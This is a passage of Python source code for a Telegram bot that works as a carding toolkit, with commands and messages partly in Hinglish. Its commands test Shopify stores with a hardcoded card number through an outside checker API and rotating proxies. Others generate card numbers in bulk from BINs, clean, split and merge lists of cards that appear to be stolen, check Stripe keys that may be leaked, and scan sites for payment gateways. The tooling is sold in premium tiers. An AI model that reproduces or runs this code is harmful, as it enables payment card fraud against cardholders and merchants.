                    session_key=skey,
                )
            except Exception:
                pass
    await event.reply(
        premium_emoji(
            f"<b>╭──────────────────────────╮</b>\n"
            f"<b>│  ⏸️ 𝘼𝙇𝙇 𝙋𝙍𝙊𝘾𝙀𝙎𝙎𝙀𝙎 𝙋𝘼𝙐𝙎𝙀  │</b>\n"
            f"<b>╰──────────────────────────╯</b>\n"
            f"<blockquote>"
            f"<b>⏸️ Global Pause :</b> <code>ON</code>\n"
            f"<b>📦 Paused Runs  :</b> <code>{paused_count}</code>"
            f"</blockquote>\n"
            f"<i>Code update ke baad <code>/resumeall</code> chalao — wahi se continue hoga.</i>"
        ),
        parse_mode="html"
    )

@bot.on(events.NewMessage(pattern=r'^/resumeall(?:@\w+)?$'))
async def resume_all_processes_handler(event):
    if not _is_owner_or_admin(event.sender_id):
        await event.reply(premium_emoji("❌ <b>Admin / Owner only!</b>"), parse_mode="html")
        return
    set_global_paused(False)
    resumed_count = 0
    for skey, sess in list(active_sessions.items()):
        if not sess.get('stopped') and sess.get('paused') != 'stopping':
            sess['paused'] = False
            resumed_count += 1
            try:
                res_obj = sess.get('results', {})
                await update_progress(
                    sess['chat_id'],
                    sess['message_id'],
                    res_obj,
                    res_obj.get('checked', 0),
                    sess.get('username', 'User'),
                    session_key=skey,
                )
            except Exception:
                pass
    await event.reply(
        premium_emoji(
            f"<b>╭──────────────────────────╮</b>\n"
            f"<b>│  ▶️ 𝘼𝙇𝙇 𝙋𝙍𝙊𝘾𝙀𝙎𝙎𝙀𝙎 𝙍𝙀𝙎𝙐𝙈𝙀  │</b>\n"
            f"<b>╰──────────────────────────╯</b>\n"
            f"<blockquote>"
            f"<b>▶️ Global Pause :</b> <code>OFF</code>\n"
            f"<b>🚀 Resumed Runs :</b> <code>{resumed_count}</code>"
            f"</blockquote>\n"
            f"<i>Sabhi processes wahi se dobara chalu ho gaye hain.</i>"
        ),
        parse_mode="html"
    )

# ============================================================
# SITE MANAGEMENT COMMANDS
# ============================================================
@bot.on(events.NewMessage(pattern=r'^/addsites?\s+(.+)'))
async def add_shopify_site(event):
    if not await gate_user_access(event, require_full_check=False):
        return
    user_id = event.sender_id
    site = event.pattern_match.group(1).strip()
    if not site.startswith("http"):
        site = f"https://{site}"

    status_msg = await event.reply(premium_emoji(f"🔄 Testing Shopify Site...\n\n<code>{site[:60]}</code>"), parse_mode="html")

    proxies = load_proxies()
    if not proxies:
        await status_msg.edit(premium_emoji("❌ No proxies available! Use /addproxy first."), parse_mode="html")
        return

    proxy = random.choice(proxies)
    test_card = "5154623245618097|03|2032|156"
    api_url = (pick_shopify_api() or SHOPIFY_APIS[0]).rstrip('?')
    url = f"{api_url}?site={site}&cc={test_card}&proxy={proxy}"

    try:
        timeout = aiohttp.ClientTimeout(total=25)
        async with aiohttp.ClientSession(timeout=timeout) as session:
            async with session.get(url) as resp:
                raw = await resp.json(content_type=None)

        response_msg = str(raw.get('Response', '')).lower()
        price = raw.get('Price', '-')

        if is_dead_site_error(response_msg):
            await status_msg.edit(premium_emoji(f"❌ Site Dead! Not Added.\n\n<code>{site[:60]}</code>"), parse_mode="html")
            return

        if await add_user_site(user_id, site):
            new_count = len(get_user_sites_sync(user_id))
            await status_msg.edit(premium_emoji(
                f"✅ Site Added to YOUR List!\n\n"
                f"📊 Your Sites: <code>{new_count}</code>\n"
                f"💰 Price: <code>{price}</code>\n\n"
                f"💡 /mysites - View | /rmsites url - Remove"
            ), parse_mode="html")
        else:
            await status_msg.edit(premium_emoji("⚠️ Already in your list!"), parse_mode="html")
    except Exception:
        await status_msg.edit(premium_emoji("❌ Test Failed! Not Added."), parse_mode="html")

@bot.on(events.NewMessage(pattern=r'^/rmsites?\s+(.+)'))
async def remove_shopify_site(event):
    if not await gate_user_access(event, require_full_check=False):
        return
    user_id = event.sender_id
    site_to_remove = event.pattern_match.group(1).strip()
    if not site_to_remove.startswith("http"):
        site_to_remove = f"https://{site_to_remove}"

    user_sites = get_user_sites_sync(user_id)
    if not user_sites:
        await event.reply(premium_emoji("❌ No sites in your list!\nUse /addsites url to add."), parse_mode="html")
        return

    found = next((s for s in user_sites if site_to_remove in s or s in site_to_remove), None)
    target = found if found else site_to_remove

    if target not in user_sites:
        await event.reply(premium_emoji("❌ Site not found in your list!\n\nUse /mysites to view."), parse_mode="html")
        return

    await remove_user_site(user_id, target)
    remaining = len(get_user_sites_sync(user_id))

    await event.reply(premium_emoji(
        f"✅ Site Removed!\n\n"
        f"🗑 <code>{target[:50]}</code>\n"
        f"📊 Remaining: <code>{remaining}</code>\n\n"
        f"💡 /addsites url | /mysites"
    ), parse_mode="html")

@bot.on(events.NewMessage(pattern=r'^/rmglobal\s+(.+)'))
async def remove_global_site_command(event):
    user_id = event.sender_id
    if not is_admin(user_id):
        await event.reply(premium_emoji("❌ <b>Access Denied</b>\n\nOnly admins can use this command."), parse_mode="html")
        return

    url_to_remove = event.pattern_match.group(1).strip()
    current_sites = load_sites()

    if url_to_remove not in current_sites:
        await event.reply(premium_emoji(f"❌ Site not found in global list: <code>{url_to_remove}</code>"), parse_mode="html")
        return

    new_sites = [site for site in current_sites if site != url_to_remove]
    async with aiofiles.open(SITES_FILE, 'w', encoding='utf-8') as f:
        for site in new_sites:
            await f.write(f"{site}\n")

    await event.reply(premium_emoji(f"✅ <b>Global Site Removed!</b>\n\n<code>{url_to_remove}</code> deleted from <code>sites.txt</code>."), parse_mode="html")

@bot.on(events.NewMessage(pattern=r'^/mysites$'))
async def view_user_sites(event):
    if not await gate_user_access(event, require_full_check=False):
        return
    user_id = event.sender_id
    user_sites = get_user_sites_sync(user_id)
    global_sites = load_sites()

    if not user_sites:
        await event.reply(premium_emoji(
            f"📋 Site Status\n\n"
            f"🔹 Your Sites: <code>0</code>\n"
            f"🔸 Global Sites: <code>{len(global_sites)}</code>\n"
            f"━━━━━━━━━━━━━━━━━━━━\n"
            f"💡 /addsites url - Add personal site\n"
            f"📋 /site - Check all sites"
        ), parse_mode="html")
        return

    if len(user_sites) <= 30:
        sites_text = "\n".join([f"{i+1}. <code>{s[:60]}</code>" for i, s in enumerate(user_sites)])
        await event.reply(premium_emoji(
            f"📋 Your Sites: <code>{len(user_sites)}</code>\n\n"
            f"{sites_text}\n"
            f"━━━━━━━━━━━━━━━━━━━━\n"
            f"🗑 /rmsites url | 💣 /clearsites\n"
            f"📋 /site - Check all"
        ), parse_mode="html")
    else:
        filename = f"mysites_{user_id}_{int(time.time())}.txt"
        with open(filename, "w", encoding="utf-8") as f:
            for s in user_sites:
                f.write(f"{s}\n")
        await event.reply(premium_emoji(f"📋 {len(user_sites)} Sites"), file=filename, parse_mode="html")
        os.remove(filename)

@bot.on(events.NewMessage(pattern=r'^/clearsites$'))
async def clear_user_sites_cmd(event):
    if not await gate_user_access(event, require_full_check=False):
        return
    user_id = event.sender_id
    user_sites = get_user_sites_sync(user_id)

    if not user_sites:
        await event.reply(premium_emoji("❌ No sites to clear!"), parse_mode="html")
        return

    count = len(user_sites)
    timestamp = datetime.now().strftime("%Y%m%d_%H%M%S")
    backup_file = f"sites_backup_{user_id}_{timestamp}.txt"
    with open(backup_file, "w", encoding="utf-8") as f:
        for s in user_sites:
            f.write(f"{s}\n")

    await clear_user_sites(user_id)
    await event.reply(premium_emoji(f"✅ Cleared {count} sites! Backup attached."), file=backup_file, parse_mode="html")
    try:
        os.remove(backup_file)
    except Exception:
        pass

@bot.on(events.NewMessage(pattern=r'^/sites?(?:@\w+)?$'))
async def site_check_command(event):
    if not await gate_user_access(event, require_full_check=True):
        return
    user_id = event.sender_id

    if is_admin(user_id):
        user_sites = get_user_sites_sync(user_id)
        global_sites = load_sites()
        sites = list(dict.fromkeys(user_sites + global_sites))
        site_type = "Admin (Manual + Bot)"
    else:
        sites = get_user_sites_sync(user_id)
        site_type = "Manual"

    if not sites:
        if is_admin(user_id):
            sites = load_sites()
            site_type = "Bot Sites"
        else:
            await event.reply(premium_emoji(
                "❌ <b>No sites available!</b>\n\n"
                "📌 <b>Add your sites first:</b>\n"
                "<code>/addsites https://yoursite.com</code>\n\n"
                "💡 <b>Check your sites:</b>\n"
                "<code>/mysites</code>"
            ), parse_mode="html")
            return

    proxies = load_proxies()
    msg = await event.reply(premium_emoji(
        f"<b>⚡ Site Checker Started</b>\n\n"
        f"👤 <b>Mode:</b> {site_type}\n"
        f"📊 <b>Total Sites:</b> <code>{len(sites)}</code>\n"
        f"🔍 <b>Testing with {'API + Proxy' if proxies else 'HTTP'}...</b>"
    ), parse_mode="html")

    alive, dead = await fast_site_check(sites, proxies=proxies)
    if not alive:
        await notify_owner_alert("DEAD SITES", f"Saare {len(sites)} sites dead nikle ({dead} dead).")

    alive_set = set(alive)
    user_sites_now = get_user_sites_sync(user_id)
    if user_sites_now:
        cleaned_user = [s for s in user_sites_now if (s if s.startswith("http") else f"https://{s}") in alive_set]
        data = await load_user_sites()
        if cleaned_user:
            data[str(user_id)] = cleaned_user
        else:
            data.pop(str(user_id), None)
        await save_user_sites(data)

    if is_admin(user_id):
        global_now = load_sites()
        if global_now:
            cleaned_global = [s for s in global_now if (s if s.startswith("http") else f"https://{s}") in alive_set]
            async with aiofiles.open(SITES_FILE, 'w', encoding='utf-8') as f:
                for s in cleaned_global:
                    await f.write(f"{s}\n")

    if alive:
        txt_file = f"working_sites_{user_id}.txt"
        with open(txt_file, "w", encoding="utf-8") as f:
            f.write("\n".join(alive))
        await bot.send_message(user_id, f"📄 **{len(alive)} Working Sites**", file=txt_file)
        os.remove(txt_file)

    if is_admin(user_id):
        buttons = [
            [
                Button.inline(f"🟢 MY SITES ({len(get_user_sites_sync(user_id))})", b"use_my_sites"),
                Button.inline(f"🔵 BOT SITES ({len(load_sites())})", b"use_global"),
            ],
            [
                Button.inline("🗑 CLEAR MY SITES", b"clear_my_sites"),
            ]
        ]
        await msg.edit(premium_emoji(
            f"<b>✅ Site Check Complete</b>\n\n"
            f"👤 <b>Mode:</b> Admin (Both)\n"
            f"📊 <b>Total Checked:</b> <code>{len(sites)}</code>\n"
            f"✅ <b>Working:</b> <code>{len(alive)}</code>\n"
            f"❌ <b>Dead:</b> <code>{dead}</code>\n"
            f"📄 <b>TXT File Sent</b> ✅\n\n"
            f"<b>👇 Choose which sites to use for checking:</b>"
        ), buttons=buttons, parse_mode="html")
    else:
        user_count = len(get_user_sites_sync(user_id))
        await msg.edit(premium_emoji(
            f"<b>✅ Site Check Complete</b>\n\n"
            f"👤 <b>Mode:</b> Your Sites\n"
            f"📊 <b>Total Checked:</b> <code>{len(sites)}</code>\n"
            f"✅ <b>Working:</b> <code>{len(alive)}</code>\n"
            f"❌ <b>Dead:</b> <code>{dead}</code>\n"
            f"📄 <b>TXT File Sent</b> ✅\n"
            f"━━━━━━━━━━━━━━━━━━━━\n"
            f"📌 <b>Your Sites:</b> <code>{user_count}</code>\n"
            f"💡 <code>/addsites url</code> | <code>/mysites</code>"
        ), parse_mode="html")

@bot.on(events.CallbackQuery(data=b"use_my_sites"))
async def use_my_sites_handler(event):
    user_sites = get_user_sites_sync(event.sender_id)
    if user_sites:
        await event.answer(f"✅ Using YOUR {len(user_sites)} sites!", alert=True)
    else:
        await event.answer("❌ No personal sites! Using bot sites.", alert=True)

@bot.on(events.CallbackQuery(data=b"use_global"))
async def use_global_handler(event):
    global_sites = load_sites()
    await event.answer(f"✅ Using BOT {len(global_sites)} sites!", alert=True)

@bot.on(events.CallbackQuery(data=b"clear_my_sites"))
async def clear_my_sites_handler(event):
    user_id = event.sender_id
    count = len(get_user_sites_sync(user_id))
    if count > 0:
        await clear_user_sites(user_id)
        await event.answer(f"✅ Cleared {count} sites!", alert=True)
    else:
        await event.answer("❌ No sites to clear!", alert=True)

# ============================================================
# PROXY MANAGEMENT COMMANDS
# ============================================================
async def _process_uploaded_proxy_file(event, reply_or_msg):
    status_msg = await event.reply(premium_emoji("📂 <b>Extracting proxies from file...</b>"), parse_mode="html")
    file_path = await reply_or_msg.download_media()
    try:
        async with aiofiles.open(file_path, "r", encoding="utf-8", errors="ignore") as f:
            content = await f.read()
    finally:
        try:
            if file_path and os.path.exists(file_path):
                os.remove(file_path)
        except Exception:
            pass

    extracted = extract_proxies_from_text(content)
    if not extracted:
        await status_msg.edit(premium_emoji("❌ <b>File mein koi valid proxy nahi mili.</b>"), parse_mode="html")
        return

    current_proxies = load_proxies()
    existing_set = set(current_proxies)
    new_proxies = [p for p in extracted if p not in existing_set]
    skipped_dups = len(extracted) - len(new_proxies)

    if new_proxies:
        async with aiofiles.open(PROXY_FILE, "a", encoding="utf-8") as f:
            for p in new_proxies:
                await f.write(f"{p}\n")
        current_proxies.extend(new_proxies)

    if len(current_proxies) == 0:
        await notify_owner_alert("NO PROXIES", "Proxy file upload ke baad bhi proxy.txt mein 0 proxies hain.")

    await status_msg.edit(
        premium_emoji(
            f"✅ <b>Proxies Extracted & Saved!</b>\n"
            f"━━━━━━━━━━━━━━━━━━━━\n"
            f"📥 <b>Extracted from File:</b> <code>{len(extracted)}</code>\n"
            f"➕ <b>Added to proxy.txt:</b> <code>{len(new_proxies)}</code>\n"
            f"⏭ <b>Already Present:</b> <code>{skipped_dups}</code>\n"
            f"📊 <b>Total in proxy.txt:</b> <code>{len(current_proxies)}</code>"
        ),
        parse_mode="html"
    )

@bot.on(events.NewMessage(pattern=r'^/addproxy(?:@\w+)?(?:\s|$)'))
async def addproxy_only_prompt_cmd(event):
    if not _is_any_admin(event.sender_id):
        return
    user_id = event.sender_id

    if event.is_reply:
        rep = await event.get_reply_message()
        if rep and rep.file:
            PENDING_PROXY_FILE_USERS.pop(user_id, None)
            await _process_uploaded_proxy_file(event, rep)
            return

    PENDING_PROXY_FILE_USERS[user_id] = time.monotonic()
    await event.reply(
        premium_emoji(
            "📥 <b>PROXY FILE AUTO-EXTRACTOR</b>\n"
            "━━━━━━━━━━━━━━━━━━━━\n"
            "<b>Apni proxy file (<code>.txt</code>, <code>.csv</code>, <code>.list</code>, <code>.json</code>) bhejo.</b>\n"
            "<i>Main khud file se proxies nikal kar proxy.txt mein save kar dunga.</i>"
        ),
        parse_mode="html"
    )

@bot.on(events.NewMessage(func=lambda e: bool(getattr(e, "file", None)) and not (e.message.text or "").startswith("/")))
async def auto_extract_waiting_proxy_file_handler(event):
    user_id = event.sender_id
    req_time = PENDING_PROXY_FILE_USERS.get(user_id)
    if req_time is None:
        return
    if (time.monotonic() - req_time) > _PENDING_PROXY_PROMPT_TTL_SEC:
        PENDING_PROXY_FILE_USERS.pop(user_id, None)
        return
    PENDING_PROXY_FILE_USERS.pop(user_id, None)
    await _process_uploaded_proxy_file(event, event.message)

@bot.on(events.NewMessage(pattern=r'^/(?:proxy|proxycount|proxies)(?:@\w+)?$'))
async def proxy_count_only_cmd(event):
    if not _is_any_admin(event.sender_id):
        return
    proxies = load_proxies()
    count = len(proxies)
    if count == 0:
        await notify_owner_alert("NO PROXIES", "proxy.txt mein 0 proxies hain.")
    await event.reply(
        premium_emoji(
            f"🔌 <b>PROXY COUNT</b>\n"
            f"━━━━━━━━━━━━━━━━━━━━\n"
            f"📊 <b>Total Proxies in proxy.txt:</b> <code>{count}</code>"
        ),
        parse_mode="html"
    )

@bot.on(events.NewMessage(pattern=r'^/(?:fetchproxy|syncproxy)(?:@\w+)?$'))
async def fetch_proxyscrape_cmd(event):
    if not _is_any_admin(event.sender_id):
        return
    existing = load_proxies()
    if existing:
        await event.reply(
            premium_emoji(
                f"✅ <b>Proxies Already Present!</b>\n"
                f"━━━━━━━━━━━━━━━━━━━━\n"
                f"📊 <b>Total in proxy.txt:</b> <code>{len(existing)}</code>\n"
                f"<i>Bot abhi inhi existing proxies ko use kar raha hai.</i>"
            ),
            parse_mode="html"
        )
        return
    msg = await event.reply(premium_emoji("⏳ <b>Fetching proxies from ProxyScrape...</b>"), parse_mode="html")
    ok, count, info = await fetch_and_save_proxyscrape_proxies()
    if ok:
        await msg.edit(
            premium_emoji(
                f"✅ <b>ProxyScrape Synced!</b>\n"
                f"━━━━━━━━━━━━━━━━━━━━\n"
                f"📊 <b>Saved Proxies:</b> <code>{count}</code>\n"
                f"🔌 <b>File:</b> <code>{PROXY_FILE}</code>"
            ),
            parse_mode="html"
        )
    else:
        await msg.edit(premium_emoji(f"❌ <b>Proxy Fetch Failed:</b> <code>{info}</code>"), parse_mode="html")

# ============================================================
# CC & UTILITY TOOLS (/gen, /scrape, /split, /merge, /sk, /scg, /ip, /iban, /fake)
# ============================================================
@bot.on(events.NewMessage(pattern=r'^/gen\s+(.+)'))
async def gen_cc_command(event):
    if not await gate_user_access(event, require_full_check=True):
        return
    user_id = event.sender_id
    if not is_premium(user_id) and not is_admin(user_id):
        await event.reply("❌ Premium / Admin only.")
        return

    try:
        sender = await event.get_sender()
        username = sender.username or f"user_{user_id}"
    except Exception:
        username = f"user_{user_id}"

    plan = "👑 ADMIN" if is_admin(user_id) else "💎 PREMIUM"
    args = event.pattern_match.group(1).strip().split()
    bins = []
    total_cards = 10000

    for arg in args:
        if arg.isdigit():
            if len(arg) <= 6:
                bins.append(arg)
            else:
                total_cards = min(int(arg), 100000)

    if not bins:
        await event.reply("❌ BIN daal.\nExample: /gen 601100 534109 40000")
        return

    per_bin = max(1, total_cards // len(bins))
    all_cards = []
    for binp in bins:
        all_cards.extend(generate_cc(binp, per_bin))

    random.shuffle(all_cards)
    all_cards = all_cards[:total_cards]

    brand, bin_type, _, bank, country, flag = await get_bin_info(all_cards[0].split('|')[0]) if all_cards else ('-', '-', '-', '-', '-', '')

    timestamp = datetime.now().strftime("%Y%m%d_%H%M%S")
    filename = f"Generated_CC_{user_id}_{timestamp}.txt"
    async with aiofiles.open(filename, 'w', encoding='utf-8') as f:
        for card in all_cards:
            await f.write(f"{card}\n")

    summary = f"""CC Generated Successfully
BINs: {', '.join(bins)}
Total Cards: {len(all_cards)}

Brand: {brand} - {bin_type}
Bank: {bank}
Country: {country} {flag}

Checked By: <a href="tg://user?id={user_id}">{username}</a> [{plan}]"""

    await event.reply(summary, file=filename, parse_mode="html")
    try:
        os.remove(filename)
    except Exception:
        pass

@bot.on(events.NewMessage(pattern=r'^/scrape(?:@\w+)?(?:\s|$)'))
async def pure_scrape(event):
    if not await gate_user_access(event, require_full_check=True):
        return
    user_id = event.sender_id
    if not is_premium(user_id) and not is_admin(user_id):
        await event.reply(premium_emoji("❌ Premium / Admin only."), parse_mode="html")
        return

    if not event.reply_to_msg_id:
        await event.reply(premium_emoji("📄 Reply to CC .txt file with /scrape"), parse_mode="html")
        return

    reply_msg = await event.get_reply_message()
    if not reply_msg or not reply_msg.file or not str(reply_msg.file.name).endswith('.txt'):
        await event.reply(premium_emoji("❌ Sirf .txt file reply kar."), parse_mode="html")
        return

    status = await event.reply(premium_emoji("<b>⚡ Pure CC Scraper Running...</b>"), parse_mode="html")
    file_path = None

    try:
        file_path = await reply_msg.download_media()
        async with aiofiles.open(file_path, 'r', encoding='utf-8', errors='ignore') as f:
            content = await f.read()

        raw_cards = extract_cc(content)
        total_found = len(raw_cards)
        unique_cards = list(dict.fromkeys(raw_cards))
        duplicates_removed = total_found - len(unique_cards)

        now = datetime.now()
        valid_cards = []
        expired = 0
        for card in unique_cards:
            try:
                _, month, year, _ = card.split('|')
                y = int(year) if len(year) == 4 else 2000 + int(year)
                m = int(month)
                if y < now.year or (y == now.year and m < now.month):
                    expired += 1
                else:
                    valid_cards.append(card)
            except Exception:
                valid_cards.append(card)

        summary = f"""<b>✅ 𝗦𝗖𝗥𝗔𝗣𝗘 𝗖𝗢𝗠𝗣𝗟𝗘𝗧𝗘</b>
━━━━━━━━━━━━━━━━━━━━
<blockquote>
📊 𝗧𝗼𝘁𝗮𝗹 𝗙𝗼𝘂𝗻𝗱 : <code>{total_found}</code>
🗑 𝗗𝘂𝗽𝗹𝗶𝗰𝗮𝘁𝗲𝘀 : <code>{duplicates_removed}</code>
⏰ 𝗘𝘅𝗽𝗶𝗿𝗲𝗱 : <code>{expired}</code>
✅ 𝗩𝗮𝗹𝗶𝗱 𝗖𝗖 : <code>{len(valid_cards)}</code>
</blockquote>
━━━━━━━━━━━━━━━━━━━━
<b>👑 𝗕𝘆 ➜ <a href="tg://user?id={OWNER_ID}">{OWNER_NAME}</a></b>"""

        await status.edit(premium_emoji(summary), parse_mode="html")

        if not valid_cards:
            await status.edit(premium_emoji("❌ No valid CC after cleaning."), parse_mode="html")
            return

        timestamp = datetime.now().strftime("%Y%m%d_%H%M%S")
        clean_file = f"Cleaned_CC_{user_id}_{timestamp}.txt"
        async with aiofiles.open(clean_file, 'w', encoding='utf-8') as f:
            for card in valid_cards:
                await f.write(f"{card}\n")

        await bot.send_message(
            user_id,
            premium_emoji(
                f"<b>📄 𝗖𝗟𝗘𝗔𝗡 𝗙𝗜𝗟𝗘 𝗥𝗘𝗔𝗗𝗬</b>\n"
                f"<blockquote>💎 𝗩𝗮𝗹𝗶𝗱 𝗖𝗖 : <code>{len(valid_cards)}</code>\n"
                f"📁 𝗙𝗶𝗹𝗲 : <code>{clean_file}</code></blockquote>"
            ),
            file=clean_file,
            parse_mode="html"
        )
        try:
            os.remove(clean_file)
        except Exception:
            pass
    except Exception as e:
        await status.edit(premium_emoji(f"❌ Error: {str(e)[:100]}"), parse_mode="html")
    finally:
        if file_path and os.path.exists(file_path):
            try:
                os.remove(file_path)
            except Exception:
                pass

@bot.on(events.NewMessage(pattern=r'^/split(?:\s+(\d+))?$'))
async def split_file_cmd(event):
    if not await gate_user_access(event, require_full_check=True):
        return
    user_id = event.sender_id
    if not is_premium(user_id) and not is_admin(user_id):
        await event.reply(premium_emoji("❌ Premium / Admin only."), parse_mode="html")
        return
    if not event.reply_to_msg_id:
        await event.reply(premium_emoji("❌ Reply to a <code>.txt</code> file with <code>/split 500</code>"), parse_mode="html")
        return

    reply_msg = await event.get_reply_message()
    if not reply_msg or not reply_msg.file or not str(reply_msg.file.name).endswith('.txt'):
        await event.reply(premium_emoji("❌ Sirf <code>.txt</code> file reply karo."), parse_mode="html")
        return

    chunk_size = int(event.pattern_match.group(1) or 500)
    if chunk_size < 10 or chunk_size > 25000:
        await event.reply(premium_emoji("❌ Chunk size 10 se 25,000 ke beech rakho."), parse_mode="html")
        return

    status = await event.reply(premium_emoji("🔄 Splitting file..."), parse_mode="html")
    file_path = await reply_msg.download_media()
    try:
        async with aiofiles.open(file_path, 'r', encoding='utf-8', errors='ignore') as f:
            content = await f.read()
    finally:
        try:
            os.remove(file_path)
        except Exception:
            pass

    cards = extract_cc(content)
    if not cards:
        await status.edit(premium_emoji("❌ File mein koi valid cards nahi mile."), parse_mode="html")
        return

    chunks = [cards[i:i + chunk_size] for i in range(0, len(cards), chunk_size)]
    if len(chunks) > 25:
        await status.edit(premium_emoji(f"❌ Too many parts ({len(chunks)}). Bigger split size use karo."), parse_mode="html")
        return

    for idx, chunk in enumerate(chunks, 1):
        part_file = f"split_{user_id}_part{idx}_of_{len(chunks)}.txt"
        async with aiofiles.open(part_file, 'w', encoding='utf-8') as f:
            await f.write("\n".join(chunk) + "\n")
        await bot.send_message(event.chat_id, premium_emoji(f"📄 <b>Part {idx}/{len(chunks)}</b> — <code>{len(chunk)}</code> cards"), file=part_file, parse_mode="html")
        try:
            os.remove(part_file)
        except Exception:
            pass
        await asyncio.sleep(0.4)

    await status.edit(premium_emoji(f"✅ <b>Split Complete!</b>\n📊 Total: <code>{len(cards)}</code> | 📁 Files: <code>{len(chunks)}</code>"), parse_mode="html")

@bot.on(events.NewMessage(pattern=r'^/merge(?:\s+(done|cancel))?$'))
async def merge_cmd(event):
    if not await gate_user_access(event, require_full_check=True):
        return
    user_id = event.sender_id
    if not is_premium(user_id) and not is_admin(user_id):
        await event.reply(premium_emoji("❌ Premium / Admin only."), parse_mode="html")
        return

    arg = (event.pattern_match.group(1) or "").lower()
    if arg == "cancel":
        if MERGE_SESSIONS.pop(user_id, None):
            await event.reply(premium_emoji("❌ Merge session cancelled."), parse_mode="html")
        else:
            await event.reply(premium_emoji("⚠️ Koi active merge session nahi hai."), parse_mode="html")
        return

    if arg == "done":
        sess = MERGE_SESSIONS.pop(user_id, None)
        if not sess or not sess["cards"]:
            await event.reply(premium_emoji("❌ Koi cards merge ke liye collect nahi hue."), parse_mode="html")
            return
        unique_cards = list(dict.fromkeys(sess["cards"]))
        out_file = f"merged_{user_id}_{int(time.time())}.txt"
        async with aiofiles.open(out_file, 'w', encoding='utf-8') as f:
            await f.write("\n".join(unique_cards) + "\n")
        await event.reply(
            premium_emoji(
                f"✅ <b>Merge Complete!</b>\n"
                f"📁 Files: <code>{sess['files']}</code> | 💳 Unique Cards: <code>{len(unique_cards)}</code>"
            ),
            file=out_file,
            parse_mode="html"
        )
        try:
            os.remove(out_file)
        except Exception:
            pass
        return

    MERGE_SESSIONS[user_id] = {"cards": [], "files": 0}
    await event.reply(
        premium_emoji(
            "📂 <b>Merge Mode Active!</b>\n"
            "Ab apne <code>.txt</code> files bhejo, aur complete hone par <code>/merge done</code> bhejo (ya <code>/merge cancel</code>)."
        ),
        parse_mode="html"
    )

@bot.on(events.NewMessage(func=lambda e: e.sender_id in MERGE_SESSIONS and e.file and str(getattr(e.file, 'name', '')).endswith('.txt')))
async def merge_file_collector(event):
    user_id = event.sender_id
    sess = MERGE_SESSIONS.get(user_id)
    if not sess:
        return
    file_path = await event.download_media()
    try:
        async with aiofiles.open(file_path, 'r', encoding='utf-8', errors='ignore') as f:
            content = await f.read()
    finally:
        try:
            os.remove(file_path)
        except Exception:
            pass
    cards = extract_cc(content)
    if cards:
        sess["cards"].extend(cards)
        sess["files"] += 1
        await event.reply(premium_emoji(f"➕ Added <code>{len(cards)}</code> cards (Files: <code>{sess['files']}</code> | Total: <code>{len(sess['cards'])}</code>). Send <code>/merge done</code> to finish."), parse_mode="html")

@bot.on(events.NewMessage(pattern=r'^/sk\s+(\S+)'))
async def stripe_key_check_cmd(event):
    if not await gate_user_access(event, require_full_check=True):
        return
    user_id = event.sender_id
    if not is_premium(user_id) and not is_admin(user_id):
        await event.reply(premium_emoji("❌ Premium / Admin only."), parse_mode="html")
        return

    key = event.pattern_match.group(1).strip()
    if not key.startswith(('pk_live_', 'pk_test_', 'sk_live_', 'sk_test_')):
        await event.reply(premium_emoji("❌ Invalid Stripe Key! Must start with <code>pk_live_</code>, <code>pk_test_</code>, <code>sk_live_</code>, or <code>sk_test_</code>."), parse_mode="html")
        return

    status_msg = await event.reply(premium_emoji("🔄 Checking Stripe Key..."), parse_mode="html")
    t0 = time.monotonic()
    key_type = ("SECRET " if key.startswith("sk_") else "PUBLISHABLE ") + ("LIVE" if "_live_" in key else "TEST")
    try:
        timeout = aiohttp.ClientTimeout(total=15)
        async with aiohttp.ClientSession(timeout=timeout) as session:
            async with session.post("https://api.stripe.com/v1/payment_methods", data={"key": key}) as resp:
                ms = int((time.monotonic() - t0) * 1000)
                body = await resp.json(content_type=None)
                err_msg = body.get("error", {}).get("message", "") if isinstance(body, dict) else ""
                if resp.status == 200:
                    st_label = "✅ VALID"
                    detail = "Accepted by Stripe API"
                elif resp.status == 401 and ("platform" in err_msg.lower() or "account" in err_msg.lower()):
                    st_label = "⚠️ VALID (Account Mismatch)"
                    detail = err_msg[:90]
                elif resp.status == 429:
                    st_label = "⚠️ RATE LIMITED (429)"
                    detail = "Too many requests"
                else:
                    st_label = "❌ INVALID"
                    detail = err_msg[:90] or f"HTTP {resp.status}"
        await status_msg.edit(premium_emoji(
            f"🔑 <b>STRIPE KEY CHECK</b>\n"
            f"━━━━━━━━━━━━━━━━━━━━\n"
            f"<b>Status:</b> {st_label}\n"
            f"<b>Type:</b> <code>{key_type}</code>\n"
            f"<b>Latency:</b> <code>{ms}ms</code>\n"
            f"<b>Info:</b> <code>{detail}</code>"
        ), parse_mode="html")
    except Exception as e:
        await status_msg.edit(premium_emoji(f"❌ Error: {str(e)[:80]}"), parse_mode="html")

@bot.on(events.NewMessage(pattern=r'^/scg\s+(\S+)'))
async def site_gateway_scanner_cmd(event):
    if not await gate_user_access(event, require_full_check=True):
        return
    user_id = event.sender_id
    if not is_premium(user_id) and not is_admin(user_id):
        await event.reply(premium_emoji("❌ Premium / Admin only."), parse_mode="html")
        return

    url = event.pattern_match.group(1).strip()
    if not url.startswith("http"):
        url = f"https://{url}"

    status_msg = await event.reply(premium_emoji(f"🔍 Scanning <code>{url}</code>..."), parse_mode="html")
    try:
        headers = {"User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/126.0.0.0"}
        timeout = aiohttp.ClientTimeout(total=25)
        async with aiohttp.ClientSession(timeout=timeout) as session:
            async with session.get(url, headers=headers, ssl=False, allow_redirects=True) as resp:
                html = await resp.text(errors="ignore")
                status_code = resp.status
                server = resp.headers.get("Server", "N/A")

        h = html.lower()
        gateways = []
        for name, needles in [
            ("Shopify", ("myshopify.com", "cdn.shopify.com", "shopify_pay")),
            ("Stripe", ("js.stripe.com", "pk_live_", "pk_test_")),
            ("PayPal", ("paypal.com/sdk", "paypalobjects.com", "data-paypal-button")),
            ("Braintree", ("braintreegateway.com", "braintree.dropin")),
            ("Square", ("squareup.com", "squarecdn.com", "sqpaymentform")),
            ("Adyen", ("adyen.com", "adyen")),
            ("Authorize.net", ("authorize.net", "accept.js")),
            ("Klarna", ("klarna.com", "klarna")),
        ]:
            if any(n in h for n in needles):
                gateways.append(name)

        cms = []
        for name, needles in [
            ("Shopify", ("cdn.shopify.com", "myshopify.com")),
            ("WordPress", ("/wp-content/", "wp-json")),
            ("WooCommerce", ("woocommerce",)),
            ("Magento", ("magento", "static/version")),
            ("Webflow", ("webflow",)),
            ("Squarespace", ("squarespace.com",)),
        ]:
            if any(n in h for n in needles):
                cms.append(name)

